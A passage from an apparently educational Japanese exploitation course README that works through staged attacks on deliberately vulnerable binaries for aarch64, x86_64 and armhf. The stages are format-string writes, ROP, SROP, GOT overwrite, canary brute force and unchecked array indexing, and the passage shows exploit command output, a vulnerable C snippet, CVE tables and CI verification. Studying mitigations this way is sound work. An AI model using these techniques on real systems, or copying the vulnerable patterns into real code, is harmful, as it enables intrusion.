x64 の段階番号は**講義番号**（aarch64 と同じ並び）で、第4章の「レベル N」とは別の番号。対応は、レベル1〜6 → `Lv1`〜`Lv6`、レベル7 → `Lv15`（GOT）、レベル8 → `Lv19`（`%s` 読み）、レベル9 → `Lv20`（静的リンク）、レベル10 → `Lv16`（ピボット）、レベル11 → `Lv21`（ret2dlresolve）、レベル12 → `Lv13`（fork の canary）、レベル13 → `Lv18`（PIE の下位2バイト）、レベル14 → `Lv22`（FORTIFY）、レベル15 → `Lv12`（書式文字列の書き込み）、レベル16 → `Lv11`（引数を積む ROP チェーン）、レベル17 → `Lv23`（範囲検査の無い添字）、番外編 → `Lv7`（ret2win）・`Lv8`（safe）・`Lv9`（global）。`Lv14`（SROP、付録D.6）と `Lv17`（mprotect、付録D.5）は第4章の独立した「レベル」節を持たず、台帳と `--list` および付録に出る。`make list` が3アーキを講義番号で横に並べた正。

armhf（32bit ARM）の段階と aarch64 の対応・本編解説は [付録D.3](#d3-32bit-armarmhf) にまとめてある。

`global` の差は面白いところで、aarch64 では 300〜2048 バイト書いても exit 0 で終わり、4096 バイト以上で .bss の先を壊して SIGSEGV になる（x86_64 版は 5000 バイトまで exit 0、20000 バイトで `malloc(): corrupted top size`）。壊れ方がアーキで違うので、この段階は「落ちないこと」だけを主張する。

### 5.28. 測定: ASLR と canary のエントロピー

「総当たりできるか」を勘で決めないために、実際に測る道具を置いた（[`entropy.py`](./entropy.py)、`--arch aarch64|x64`）。aarch64 を 200 回サンプルした実測値はこう。

```console
$ /usr/bin/python3 entropy_aarch64.py --n 200
PIE: n=200 ユニーク=200 ページ換算レンジ=8575309136 （約 2^33） 低位12ビットは常に0=True
     最小=0xaaad54090000 最大=0xca9f615e0000
canary: n=200 ユニーク=200
     最下位バイトが 0x00 の割合=200/200
     byte0: 種類=1 平均=0.0
     byte1: 種類=137 平均=132.1
     ...
```

- PIE ベースは 200 回すべて違う値で、レンジは約 2^33 ページ。**総当たりが非現実的なのは桁の数ではなく「1 回あたりのコスト」のため** —— 2^33 を毎秒 100 万回試せれば**約 2.4 時間**で済んでしまう（`2^33 / 10^6 = 8590 秒`）。実際の 1 回はプロセスの起動とクラッシュ判定を含むのでミリ秒〜それ以上かかり、そこが効いて年単位になる（Lv13 の fork サーバでも毎秒数百回の実測）。低位 12 ビットが常に 0 なのはページ境界だから
- **`ページ換算レンジ` はエントロピーではなく「サンプルの最大−最小」**なので、200 回で 200 通り出たことを「2^33 通りある」と読み替えないこと。**上限はサンプル数で決まる**（8 回しか取らないと、どれだけ広くても「8 通り」しか見えない）
- canary は 200 回すべて別の値。最下位バイトは必ず `0x00`（`0` 終端で `puts` が止まる理由でもある）。残り 7 バイトはそれぞれ 132〜146 種類で、ほぼ一様。つまり実効 56 ビット
- ただし **Lv13 の fork サーバでは 1 プロセス内で値が固定**なので、この 56 ビットは「プロセスをまたぐと効くが、fork を繰り返すサーバでは 1 バイトずつ潰せる」ことになる。数字と攻撃の関係がここで繋がる

`--arch x64` では同じものを x64 の題材（`hello_pie` / `hello_fmt`）で測る。**下位 16 ビットが何通りあるか**を出すので、Lv18 で何通り試す必要があるかの根拠になる。

```console
$ /usr/bin/python3 entropy.py --arch aarch64 --n 30
PIE: n=30 ユニーク=30 ページ換算レンジ=8285109040 （約 2^33） 低位12ビットは常に0=True
     下位16ビット: ['0x0']（1 通り） ← 下位2バイト書き換えで試す候補数

$ /usr/bin/python3 entropy.py --arch x64 --n 8        # この箱（qemu 越し）
PIE: n=8 ユニーク=1 ページ換算レンジ=0 （約 2^0） 低位12ビットは常に0=True
     最小=0x555555556000 最大=0x555555556000
     下位16ビット: ['0x6000']（1 通り）
```

- **aarch64 は下位 16 ビットが 30/30 で `0x0`**（64KB 境界）なので、下位2バイト書き換えの候補は実質1つ。x64 ネイティブは 4KB 境界までしか揃わず値も毎回動くので 16 通り必要で、そこが Lv18 を fork サーバにした理由
- qemu 越しの x64 はベースが固定されるので 1 通り（測定値は[付録D.5](#d5-qemu-越しの検証をどこまで信用するか)）。**同じ段階が環境によって 1 通りにも 16 通りにもなる**のがこの段階の面白さ

### 5.29. Lv22: FORTIFY_SOURCE が止めるもの

`hello_aarch64_fmt_fortify`（`hello_aarch64_fmt` と同じソースを `-O1 -D_FORTIFY_SOURCE=2` でビルド。**FORTIFY は -O1 以上でしか効かない**）。x64 のレベル14（Lv22）と同じ3つの顔が aarch64 でも出る:

```console
$ /usr/bin/python3 exploit_aarch64.py --level=Lv22
1) 素の %p 連打: rc=0 canary=b'0x…00' → 通る      ← 40 番目が canary
FORTIFY_LEAK_PLAIN_OK
2) 位置指定 %41$p: rc=-6 → 止まった                ← *** invalid %N$ use detected ***
FORTIFY_NDOLLAR_BLOCKED
3) %hn の書き込み: rc=-6 → 止まった                 ← *** %n in writable segments detected ***
FORTIFY_WRITE_BLOCKED_AARCH64
```

- 素の `%p` 連打では **40 番目**が canary。**Lv5 の `%41$p` と 1 つずれるのはビルド差**で、位置指定の数え方ではない（同一プロセスで実測: `%41$p` == 41 番目の `%p`。`-O0` の `hello_aarch64_fmt` は 41 番目、`-O1` の FORTIFY 版は 40 番目）
- **Lv12（`%hn` で戻り先を書く）と Lv15（GOT 書き換え）は、この題材では FORTIFY があると不可能**（`buf` がスタック上なので書き込み口が消える）。リーク側は素の `%p` 連打で残る
- **`%n` が止まるのは「書式文字列が書き込み可能なメモリにあるとき」だけ**。glibc の `__printf_chk` はその条件で `*** %n in writable segments detected ***` / `*** invalid %N$ use detected ***` を出して abort する。本教材の題材は `printf(buf)` で **`buf` がスタック上（書き込み可）**なので止まるが、書式が `.rodata` のリテラルなら `%n` は**そのまま通る**（この箱で実測: `printf("A%n", &x)` は `x=1`・rc=0 で abort しない。スタックの書式に差し替えると abort）
- **FORTIFY は溢れそのものは止めない**。Lv22 の題材は canary も有効なので、「止めたのが FORTIFY か canary か」は切り分けが要る（Lv22 が見ているのは書き込みの abort で、溢れの停止ではない）
- checksec は `fortify_source: yes` を報告する（この段階の `expect` には `fortify_source` も入れてある）


### 5.30. Lv23: 範囲検査の無い添字（CWE-129）

`hello_idx.c`（**3アーキ共通**。マーカーだけ `-DMARKER` で差し替える）を、**canary・NX・PIE・ASLR を
全部有効にしたまま**攻略する段階。穴は題材の 1 行:

```c
char grid[64];       /* .bss。この表の bounds は誰も見ていない */
grid[i] = (char)v;   /* i は long。負でも巨大でも通る（CWE-129） */
```

`i` は相対オフセットなので **PIE のベースで打ち消し合う**（リーク不要）。`-z lazy`（部分 RELRO）
なので `fflush` の GOT はまだ自分の遅延スタブを指したまま。そこを `win()` に向け替えると、
main の最後の `fflush(stdout)` で `win` が走る。

```console
$ /usr/bin/python3 exploit_aarch64.py --level=Lv23
[*] base=0xbff497b60000 win=0xbff497b609e8 fflush@got(未解決)=0xbff497b607f0 grid=0x20068
[*] 書き換えたのは下位 2 バイト（上位 6 バイトはベースのまま）: byte0=0xe8@grid[-40], byte1=0x09@grid[-39]
index? value? stored -40 232
index? value? stored -39 9
index? PWNED_IDX_AARCH64_LV23
[*] exit status = 0
```

- 書いたのは **2 バイトだけ**（上位 6 バイトはベースのまま）。aarch64 はページが 64KB なので
  PIE のベースは下位 16 ビットが 0 になり、リンク時の下位バイトがそのまま使える（実測 5/5 同値）
- **canary は無関係**（リターンアドレスを触っていない）。**NX も無関係**（コードを置いていない）。
  **PIE も無関係**（インデックスは相対）。止まるのは **RELRO=full** のときだけ（GOT が読み取り専用）
- つまり「緩和策を積めば安全」ではなく、**範囲検査の欠如（CWE-129）を止めるのは呼び出し側の検査だけ**

x86_64 と armhf は同じ題材・同じ手順だが、ベースの扱いだけが違う（[レベル 17](#レベル-17-範囲検査の無い添字で未解決-got-を書き換えるaarch64-の-lv23-と対) と [D.3](#d3-32bit-armarmhf)）:

- **x86_64**: ページが 4KB なのでベースのビット 12-15 が乱数。リンク時の下位バイトで書くと
  実測では `0x5555555511e9` に飛んで SIGSEGV した。検証ハーネスから `/proc/<pid>/maps` で
  ベースを読み、未解決 GOT の実際の値も `/proc/<pid>/mem` で見てから違うバイトだけを書く
- **armhf**: qemu-arm はゲストの ASLR を実装しないので配置は固定。実測は GOT `0x400508` /
  `win` `0x400690` で、下位 2 バイトの書き換え


## 6. まとめ：危険度は文脈次第

### 3アーキの対応表（同じ講義を、同じ順で）

aarch64 が本編、x86_64 は同じ話をなぞる移植編、armhf は ARM32 の制約（Thumb・`lr`・qemu の限界）を
足した版です（armhf の解説本編は [付録D.3](#d3-32bit-armarmhf)）。**同じ「緩和策 → 破り方」の組（講義番号 1〜23）を、3アーキで並べるとこうなります。**
段階番号はアーキごとに独立しているので、**同じ番号が別の講義**を指す場合があります（たとえば aarch64/armhf の `Lv10` は ret2libc だが x86_64 では `Lv3` が兼ねます。全3アーキで `Lv15`=GOT 書き換え・`Lv22`=FORTIFY_SOURCE に揃えています）。横に並べた正は [`lessons.py`](./lessons.py) で、`make list` が同じ表を出します。

| 何を示す段階 | aarch64 | x86_64 | armhf |
| --- | :---: | :---: | :---: |
| 緩和策なし・スタックのコードが走る | Lv1 | Lv1（qemu では SKIP） | Lv1 |
| PIE / ASLR の対照 | Lv2 | Lv2 | Lv2（ASLR は qemu が効かせないので PIE の対照） |
| NX の対照（同じペイロードで止まる） | Lv3 | Lv3 | Lv3 |
| 既定防御で届かないことの確認（陰性対照） | Lv4 | Lv4 | Lv4 |
| 書式文字列でリーク | Lv5 | Lv5 | Lv5 |
| `read()` は NUL 終端しない | Lv6 | Lv6 | Lv6 |
| ret2win（リーク不要） | Lv7 | Lv7 | Lv7（番外） |
| 正しい書き方（`%255s`） | Lv8 | Lv8 | Lv8（番外） |
| グローバル配列にはカナリアが付かない | Lv9 | Lv9 | Lv9（番外） |
| ret2libc | Lv10 | Lv3 | Lv10 |
| ROP チェーンで引数を積む（syscall / 関数） | Lv11 | Lv11 | Lv11 |
| 書式文字列の**書き込み**（`%hn`） | Lv12 | Lv12 | Lv12 |
| fork サーバの canary 総当たり | Lv13 | Lv13 | Lv13 |
| SROP（`rt_sigreturn`） | Lv14 | Lv14 | Lv14（**SKIP**: qemu-arm が実装しない） |
| 部分 RELRO の GOT 書き換え | Lv15 | Lv15 | Lv15 |
| フレームを壊してピボット | Lv16 | Lv16 | Lv16 |
| `mprotect` で NX を外す | Lv17 | Lv17 | Lv17 |
| PIE の下位バイト書き換え | Lv18 | Lv18 | Lv18（**SKIP**: ベース固定で総当たり不可） |
| `%s` で任意読み出し | Lv19 | Lv19 | Lv19 |
| 静的リンクで libc 無し | Lv20 | Lv20 | Lv20 |
| ret2dlresolve | Lv21 | Lv21 | Lv21（**SKIP**: リンカ配置が離れすぎ） |
| FORTIFY_SOURCE | Lv22 | Lv22 | Lv22 |
| 範囲検査の無い添字（CWE-129） | Lv23 | Lv23 | Lv23 |

**armhf の3講義は「SKIP 段階」として実装してある（実測で理由を確かめる）**

qemu-arm と題材のリンカ配置の都合で、この箱では実演できません（qemu 側の制約の一覧は[付録D.5](#d5-qemu-越しの検証をどこまで信用するか)）。ただ「できない」と書くだけでは
根拠が残らないので、**Lv14 / Lv18 / Lv21 は「その理由が本当かを毎回測る段階」**にしてあります
（`--level Lv21` で走らせると `RESULT: Lv21 SKIP (<理由>)`、理由が崩れたら FAIL）。

| 段階 | 講義 | 何を測って「実演できない」と言うか |
| --- | --- | --- |
| Lv14 | SROP | `r7=173` で `svc #0` → `-strace` に `rt_sigreturn((nil)) = -1 errno=513 (Successful exit from sigreturn)` が出て SIGSEGV（qemu がフレームを読まない） |
| Lv18 | PIE の部分書き換え | `%71$p` の PIE 戻り先が3回とも同値（qemu はベース固定）＝ 総当たりの余地が無い |
| Lv21 | ret2dlresolve | `.rel.plt=0x10370` と `.bss=0x30044` の距離が約130KB。pwntools も `Could not satisfy setRegisters({'r0': …})` で組めない（`likely impossible ... too big gap`） |

### 段階と実例（CWE・CVE・手法論文）の対応表

本教材の段階は「バグの型（CWE / 代表 CVE）」を扱うものと「緩和策・攻撃手法（原典論文）」を示すものに分かれます。CVE が歴史的に立つのは主に古典スタック溢れと書式文字列の2クラスであり、手法・緩和策の段階は代表的な手法論文・一次資料に帰属します:

| 段階群（講義） | 主な CWE | 代表 CVE・歴史実例 / 原典・手法論文 |
| --- | --- | --- |
| 古典スタック溢れ（Lv1〜Lv4 / Lv7〜Lv9） | CWE-121 / CWE-120 / CWE-787 / CWE-676 | **1988 Morris Worm**（pre-CVE, [RFC 1135](https://www.rfc-editor.org/rfc/rfc1135)）/ **Code Red**（CVE-2001-0500）/ **SQL Slammer**（CVE-2002-0649）/ **Blaster**（CVE-2003-0352）/ **Sasser**（CVE-2003-0533） / Aleph One, Phrack 49（1996） |
| 非 NUL 終端 `read` リーク（Lv6 / Lv10） | CWE-125 / CWE-121 | 代表 CVE なし（非 NUL 終端読み取りの情報漏えいと ret2libc を組み合わせた教材構成） |
| 書式文字列バグ（Lv5 / Lv12 / Lv15 / Lv19 / Lv22） | CWE-134（読: CWE-125 / 書: CWE-123） | **wu-ftpd `SITE EXEC`**（CVE-2000-0573）等の書式文字列脆弱性群 / glibc `_FORTIFY_SOURCE`（2004〜） |
| ROP / ret2libc / スタックピボット（Lv10 / Lv11 / Lv16 / Lv20） | CWE-121 | 代表 CVE なし＋手法原典: Solar Designer（1997 ret2libc）/ **Shacham, CCS 2007**（*The Geometry of Innocent Flesh on the Bone*） |
| fork canary・PIE 部分書き換え（Lv13 / Lv18） | CWE-121 / CWE-330 相当文脈 | 代表 CVE なし＋手法論文: **Bittau et al., IEEE S&P 2014**（*Hacking Blind*, fork サーバのバイト単位探索） |
| 実行時 `mprotect`（Lv17） | CWE-121 | 代表 CVE なし＋PaX / W^X 時代のシェルコード実行回避手法（PaX チーム 2001–2003） |
| SROP（Lv14） | CWE-121 | 代表 CVE なし＋手法論文: **Erik Bosman & Herbert Bos, IEEE S&P 2014**（*Framing Signals*, DOI `10.1109/SP.2014.23`） |
| ret2dlresolve（Lv21） | CWE-121 | 代表 CVE なし＋手法原典: **Nergal, Phrack 58 §5**（2001-12-28, *The advanced return-into-lib(c) exploits*） |
| 範囲検査の無い添字（Lv23） | CWE-129 / CWE-123 | 代表 CVE なし（境界検査欠如による相対オフセットでの ASLR/PIE 相殺＋GOT 書換えモデル） |


## 検証（`make verify`）

### 基本の 3 入口＋補助コマンド

基本の検証入口は **ネイティブ / 全アーキ並列 / ホスト自動選択** の 3 つ、残りは高速化・詳細調査用の補助ターゲットです:

| 区分 | コマンド | 何を回すか | 使いどころ |
| --- | --- | --- | --- |
| 基本 | `make verify`（`./verify.sh`） | aarch64 全段階を実環境（または qemu）で検証 | arm64 手元検証 |
| 基本 | `make verify-native` | ホストアーキをネイティブ実行（aarch64→`verify.sh`、x86_64→`x64` を `cc` でビルドして `verify_x64.sh`） | 手元と CI の共通入口 |
| 基本 | `make verify-all` | `tools/verify_all.sh` が aarch64＋x64＋armhf を並列実行（ログは `.verify-all/run-*/`） | 3 アーキ一括確認 |
| 補助 | `./verify.sh --quick` / `--repeat N` | `--quick`: 確率系の10回集計を省略 / `--repeat N`: 全段階 N 回 | PR ゲート / 取りこぼし検出 |
| 補助 | `make stress` / `make clone-check` | `stress`: 並列＋`--repeat 2`＋10回 / `clone-check`: clean clone でビルド・疎通・lint・test・list | リリース前点検 |
| 補助 | `make list` / `make list-by-arch` / `make tools` | `list`: 講義番号横断表 / `list-by-arch`: 全段階一覧 / `tools`: `sigframe_dump*` と `cet_probe` | 一覧確認・レイアウト実測 |

`make x64 X64CC=cc` のように `X64CC` を差し替えると、x86_64 ホストでは cross の gcc 無しで x64 をビルドできる（Makefile 側でもホストアーキを自動判別します）。

> **SKIP の 3 形態と用語の整理（T442 / T443 / T444）**:
> - **SKIP の扱い**: **x64 Lv1** は `-z execstack` 実行を試みてホストが非 x86_64 のときだけ SKIP（失敗時検査つき）、**armhf Lv14/18/21** は実演不可を能動実証するブロック検証段階（`SKIP` 接頭辞マーカー）、**aarch64** は `SKIP_LEVELS="14"` 指定＋`--assert-skips` で環境制約を毎回再実証します。
> - **「デフォルト防御フル」の境界**: 通常の素ビルドは `Canary + NX + PIE + ASLR` が共通で、Ubuntu/Debian の gcc は `-Wl,-z,now` 既定で Full RELRO、`FORTIFY_SOURCE` は `-O1` 以上（Lv22）で有効化されます。なお No PIE / No Canary の Lv1 等でも現代リンカが `Partial RELRO` を付与するため `relro: partial` になります。
> - **GOT（`.got` vs `.got.plt` vs `elf.got`）**: Partial RELRO（`-Wl,-z,relro,-z,lazy`）では、x64/aarch64 の `.got` 本体は RELRO 領域内（読み取り専用）に収まる一方、`printf@got` 等の遅延解決スロットは **`.got.plt` 側（RELRO 外・書き込み可）** に置かれます（armhf は `.got` 全体が RELRO 外）。pwntools の `elf.got` はシンボル解決スロット側を引くためそのまま書けます。

`--quick` の意味は3つの検証スクリプトで同じ（確率要素のある段階の10回集計を省く）。**`--repeat N`** を付けると全段階を N 回ずつ回す（1発勝負の段階に残るタイミング依存の取りこぼしを炙り出す。夜間は x64 と armhf が `--repeat 2`）。どの段階を何回回すかは**台帳の `flaky`（回数）が正**で、3つの verify スクリプトはそれを読む（1回の成功では根拠にならない段階 —— canary・ASLR・ベースが毎回変わるもの —— に付けてある。x64 は現在 Lv5/Lv6/Lv12/Lv13/Lv15/Lv18/Lv19/Lv22 の8段階が各10回）。ここを手書きにすると台帳・verify・README で4重管理になり、外れ方がバラバラになった（T55）。

**合格線は 10/10 固定ではない。** 環境変数 `MIN_OK` で決まり、既定は **9/10**（1 回の取りこぼしを許す）。0 許容は数ヶ月で必ず破れる —— 1 run の失敗率が 0.1% でも、確率系のグループが 22 個ある夜間の緑は 80%（約 5 夜に 1 回は赤）になる。だから「フレークを握りつぶす」のではなく、**取りこぼした回のログを `*_fail_<時刻>_<回>.log` に残して許す**形にした（成功分は消す）。同じ段階で取りこぼしが続くようなら、それは段階の側を直す合図。夜間で厳しく見たいときは `MIN_OK=10` を渡す。

- 失敗した回のログは `*_fail_*.log` に残る（以前は常に `_1.log` を tail していたので、`_1` が成功していると原因が見えなかった）

**SKIP は理由つきで、根拠も毎回取り直す。** `SKIP_LEVELS="14" SKIP_REASON="…" ./verify.sh` のように飛ばす段階を明示し、`--assert-skips` を付けると「SKIP した段階が本当にこの環境では通らない」ことを実際に走って確かめる。通るようになっていたら SKIP を外すべき合図として FAIL にする（黙って腐らせない）。

**起動前の緩和策チェックは両アーキで同じ。** どの段階も、題材を起動する前に `checksec --output=json` で実際の緩和策を見て、台帳（`levels_*/registry.py` の `expect`）と突き合わせる。ビルドオプションが README とずれていたら段階を実行せずに FAIL にする（x64 は `x64/` のバイナリを測るので `make x64` が前提）。

**静的な自己点検は `make lint`。** `shellcheck`（すべての `.sh`）、Python の構文（`compileall`）、この README の内部リンク・実測値（[`tools/check_readme.py`](./tools/check_readme.py) / [`tools/readme_facts.py`](./tools/readme_facts.py)）、CI workflow YAML を点検する。CI でも各ジョブの最初に回している。

### CI（`.github/workflows/verify.yaml`）

**参考記録スナップショット（導入初期の実測、最新状況は冒頭 GitHub Actions バッジ参照）**: push `QUICK=1` 時は x86_64 ジョブ約 281 秒 / aarch64 ジョブ約 99 秒、apt の `.deb` キャッシュ＋`python3-pwntools` apt 採用で依存導入は 304 秒 → 約 23 秒に短縮（`bea8bbb`）。夜間相当フル実行は `workflow_dispatch` で `full=true` を選ぶと回せます（確認済み例: run `41129592638` / 初期夜間 2026-10-22〜10-29 の連続 success 記録。固定日付や所要秒数は環境更新で変動する参考値です）。

狙いは「**全段階が、少なくとも1回はそのアーキのホストでネイティブに走る**」こと。qemu 越しの検証はスタックの実行可否・ゲスト PIE の固定など制約が多いので、qemu だけで回すと一番怪しい経路だけを見ることになる。

各ジョブの段階は「依存を入れる → 静的な自己点検（`make lint`）→ 警告検査（`make warncheck`）→ 単体テスト（`make test`）→ `make verify-native` → 交差（qemu）→ 毎回 `/tmp/hello-verify-*` 等のログと `timings.tsv` を artifact 保存」。

- `ubuntu-26.04`（x86_64 ネイティブ）… x64 の段階をネイティブで＋aarch64 を qemu 越しに（`SKIP_LEVELS="14"`）
- `ubuntu-26.04-arm`（aarch64 ネイティブ）… aarch64 の段階をネイティブで＋x64 を qemu 越しに（この箱と同じ経路）
- push / PR は `QUICK=1`（各段階1回）、夜間（UTC 18:00）は確率系を10回ずつ（直近の実行結果は上記 workflow バッジで自動確認可能）
- 交差のステップは `--assert-skips` 付きで、SKIP した段階が本当に通らないことも毎回確かめる
- 夜間の合格線も `MIN_OK`（既定 9/10）。取りこぼした回のログは artifact の `*_fail_*.log` に残る

> ⏰ **60 日動かないと夜間が止まる。** 公開リポジトリの scheduled workflow は、**リポジトリの活動が 60 日無いと GitHub が自動で無効化する**（仕様）。**通常の push では復活しない** —— cron の行を触るコミットを入れるか、`gh workflow enable verify` を打つ。夜間だけが `QUICK=0` なので、止まると「確率系を 10 回回した証拠」が消える（気づかないまま数ヶ月経ちうる）。止まっていないかは `gh workflow list --all` の `verify` が `active` かで見る（`disabled_manually` / `disabled_inactivity` なら止まっている）。

**実測（2026-10-20 時点の最新回。当時は x64 が 16 段階・aarch64 が 21 段階だった）**:
`ubuntu-26.04`（x64 ネイティブ）は `PASS=16 FAIL=0 SKIP=0`、`ubuntu-26.04-arm`
（aarch64 ネイティブ）は aarch64 が ALL PASS で x64 の qemu 越しが
`PASS=15 FAIL=0 SKIP=1`。**いまは x64 22 段階・aarch64 23 段階・armhf 23 段階**なので、
数字は同じではない（下の付録Dの実測と `make list` を見ること）。ネイティブでは **Lv1
（`-z execstack`）も通る**（SKIP が消える）ので、qemu の SKIP は段階の欠陥ではなく
*qemu の制約*だと、この2ジョブの数字で言い切れる。逆向き（x86_64 ホストで aarch64 を
qemu 越し）は 22/23 で、SKIP は Lv14（SROP）の1つだけ（Lv23 追加後。数字は次の CI run で更新する）。

**期待値には環境依存の定数が残っている**（libc の戻り先オフセット、フレームのオフセット、`-fcf-protection` の有無で変わる PLT0）。イメージが違えば落ちうるので、落ちた段階は「定数を実行時に導出する」か「イメージごとの期待値表に分ける」で直す。実際、x64 の libc 戻り先オフセットは定数（cross の libc 用の `0x2a601`）をやめて、実行時に1回だけ較正する形（`x64qemu.libc_ret_offset()`）に変えた。

## 付録A. ビルドと実行コマンド一覧

```console
$ make                 # hello（防御フル・通常ビルド）
$ ./hello              # 標準入力を echo するだけ

# x64 の段階は `x64/` のバイナリを使う。**先に1回 make x64**（`make hello_vuln` は
# ホストの cc でリポジトリ直下に作るので、x64 の段階はそれを見ない）
$ make x64                                             # x64 は x64/ に作る

# レベル1〜3（緩和策を段階的に有効化）
$ ./exploit_x64.py --level Lv1            # Lv1: 緩和策なし（x86_64 以外のホストでは SKIP）
$ ./exploit_x64.py --level Lv2            # Lv2: ASLR 有効（突破口A）
$ ./exploit_x64.py --level Lv3            # Lv3: NX も有効（対話シェル）

# レベル4〜6（デフォルト防御フル）
$ ./exploit_x64.py --level Lv4            # Lv4: リーク口が無く不可
$ ./exploit_x64.py --level Lv5            # Lv5: 書式文字列バグ→陥落
$ ./exploit_x64.py --level Lv6            # Lv6: read() →陥落

# 番外
$ ./exploit_x64.py --level Lv7            # ret2win
$ python3 -c 'print("A"*5000)' | ./x64/hello_safe       # 溢れない（正常終了）
$ python3 -c 'print("A"*5000)' | ./x64/hello_global     # 正常終了（落ちない）
$ python3 -c 'print("A"*20000)' | ./x64/hello_global    # malloc(): corrupted top size（rc=134）

$ make clean           # 生成物を削除（aarch64 のビルドと x64/ も消す）
```

検証・点検まわりの入口:

```console
$ make verify-native                    # ホストのアーキをネイティブに（手元と CI の共通入口）
$ QUICK=1 make verify-native            # 確率系の10回集計を省く（約1分半）
$ make verify-all                       # aarch64 ネイティブ＋x64＋armhf を並列で（この箱では qemu 越し）
$ ./verify_armhf.sh                     # armhf だけ（確率系の再現性も見る。段階と回数は台帳の `flaky` が正: 現在は Lv1/Lv5/Lv7/Lv10 が各10回、Lv8 が3回）
$ make test                             # 切り出した部品の pytest（fmtpayload など）
$ make lint                             # shellcheck・Python 構文・README の内部リンク
$ make lv LV=12                         # aarch64 の単段階
$ make x64lv LV=Lv18                   # x64 の単段階
$ /usr/bin/python3 exploit_armhf.py --level Lv5  # armhf の単段階（qemu-arm 越し）
$ /usr/bin/python3 exploit_aarch64.py --list     # 段階と題材・緩和策の一覧
$ /usr/bin/python3 exploit_armhf.py --all        # armhf の23段階をまとめて（実測 19 秒、うち SKIP 3）
$ /usr/bin/python3 entropy.py --arch x64 --n 50  # ベースの下位16ビットが何通りか
```


## 付録B. ファイル一覧

ソース（`hello.c` は無改変、各変種は 1 点だけ違う）:

- `hello.c` … 題材。`scanf("%s")` のオーバーフロー＋安全な echo。
- `hello_fmt.c` … echo を `printf(buf)` に（書式文字列バグ）。`hello_fmt_lazy`（部分 RELRO）と `hello_fmt_fortify`（`-O1 -D_FORTIFY_SOURCE=2`、レベル14/Lv22）はこのソースのビルド違い。
- `hello_read.c` … 入力を `read(0,buf,512)` に（NUL 非終端）。
- `hello_safe.c` … `scanf("%255s")`（正しい修正版）。
- `hello_win.c` … バックドア `win()` を追加（ret2win 用）。
- `hello_global.c` … `buf` をグローバルに（カナリア非対象）。
- `hello_idx.c` … Lv23 の題材（**3アーキ共通**。マーカーだけ `-DMARKER` で差し替える）。`grid[i]` の i を検査しない（CWE-129）。
- `gadgets.S` … `hello.c` に無い ROP ガジェット（`pop rdi/rsi/rax/rdx/rsp` / `jmp rsp` / `syscall`）を供給。

攻略スクリプト（x64 の入口は `exploit_x64.py`。段階の実装は `levels_x64/`）:

- `exploit_x64.py` … `--level Lv15` / `--all` / `--list` / `--verbose`。段階の実装は `levels_x64/` から遅延 import する
- `levels_x64/` … 段階ごとの実装（旧 `exploit_*.py`）。`common.py` が pty の対話補助・`/proc/<pid>/maps` からのベース取得・qemu 越しの起動をまとめ、各モジュールは `from .common import *` で使う。`registry.py` が「段階 →（モジュール・判定マーカー・説明）」の表

- `levels_x64/lv01_shellcode.py` … Lv1。`jmp rsp` ＋ シェルコード（ASLR 無効）。
- `levels_x64/lv02_aslr.py` … Lv2。ASLR 有効（突破口A: 固定 `jmp rsp` でスタックのシェルコードへ）。libc リークと NX 版は段階として切り出してあり、`Lv2` のモジュールにフラグは無い（`Lv3` が `pop_shell_nx()` を使う）。
- `levels_x64/lv04_default_prot.py` … Lv4。素の `hello` がカナリア abort ＆リーク不能で乗っ取れないことを実測。
- `levels_x64/lv05_fmt_leak.py` … Lv5。書式文字列リーク（カナリア+libc）→ ret2libc。
- `levels_x64/lv06_read_leak.py` … Lv6。`read` の非 NUL 終端リーク（カナリア+libc）→ ret2libc。
- `levels_x64/lv22_fortify.py` … x64 の Lv22（レベル14）。FORTIFY が `%n` と位置指定 `%N$` を止めて素の `%p` 連打だけが残ることの実測
- `levels_x64/lv07_ret2win.py` … バックドア `win()` への ret2win（16B 整列の `ret` 付き）。

AArch64 版（5 章）:

- `hello_aarch64.c` … Lv1〜Lv4 の題材（`main` → `vuln` の2段）。
- `hello_aarch64_fmt.c` / `hello_aarch64_read.c` … Lv5 / Lv6。`hello_aarch64_fmt_fortify`（`-O1 -D_FORTIFY_SOURCE=2`、Lv22）は fmt のビルド違い。
- `hello_aarch64_safe.c` / `hello_aarch64_win.c` / `hello_aarch64_global.c` … 番外（Lv8 / Lv7 / Lv9）。
- `hello_aarch64_fork.c` … Lv13。fork サーバ（長さ 2 バイト + 本体のバイナリ入力）。
- `hello_aarch64_big.c` … Lv14。`read(0, buf, 8192)` で SROP のフレームを入れる。
- `gadgets_aarch64.S` … `gadget_exec_cmd` / `gadget_jmp_sp` / `gadget_set_x0` (＋`_aligned`) / `gadget_set_x1,x2,x8` / `gadget_syscall` / `gadget_sigreturn`。
- `exploit_aarch64.py` … `--level Lv12`（`12` でもよい。`--list` で一覧、`--all` で全部）。各段階の前に `checksec` で緩和策を確認する。`process()` は `aarch64qemu.py` 経由なので、x86_64 ホストでは qemu 越しに走る
- `levels_aarch64/` … 段階ごとの実装（**1段階 = 1モジュール**）。`common.py` が定数・起動・checksec・リークを持ち、各モジュールは `from .common import *` で受け取る。`registry.py` が「段階 →（モジュール・題材・ASLR・期待する緩和策・マーカー・説明）」の台帳、`__init__.py` が遅延 import の `load()` / `run_level()`
  - 基礎・対照: `lv01_no_mitigation.py`（Lv1）、`lv02_aslr.py`・`lv03_nx.py`（対照つきの Lv2/3）、`lv04_default_prot.py`、番外 `lv07_ret2win.py`・`lv08_safe_version.py`・`lv09_global_buf.py`
  - 書式・`read` リーク: `lv05_fmt_leak.py`・`lv12_fmt_write.py`・`lv15_got_overwrite.py`・`lv19_fmt_read.py`・`lv06_read_leak.py`・`lv10_ret2libc.py`・`lv17_mprotect.py`
  - ROP・総当たり・SROP: `lv11_rop_chain.py`・`lv16_pivot.py`・`lv20_static_syscall.py`・`lv21_dlresolve.py`・`lv13_fork_canary.py`・`lv18_pie_partial.py`・`lv14_srop.py`
  - `expect.py` … 「期待どおり動くか」だけを見る段階（1/4/7/8/9）の共通本体
  - 段階を足すときは、**この表のとおり 1 段階で 20 か所以上を触る**（Lv23 を実際に足したときの実測: **24 ファイル / +584 行**）。「実装モジュールと `registry.py` の2か所」では終わらない:
    - 題材（`hello_idx.c`。3アーキ共通にするなら `-DMARKER` で差し替え）と `Makefile`（変数・レシピ・`VARIANTS`/`X64BINS`/`AARCH64_BINS`/`ARMHF_BINS`）と `.gitignore`
    - 3アーキぶんの `lvNN_*.py` と `registry.py`（`LEVELS` と `ORDER`）と `lessons.py` の1行
    - 検証の入口: `verify.sh` の `seq`、`verify_x64.sh` の `run`、`verify_armhf.sh` の `LEVELS`
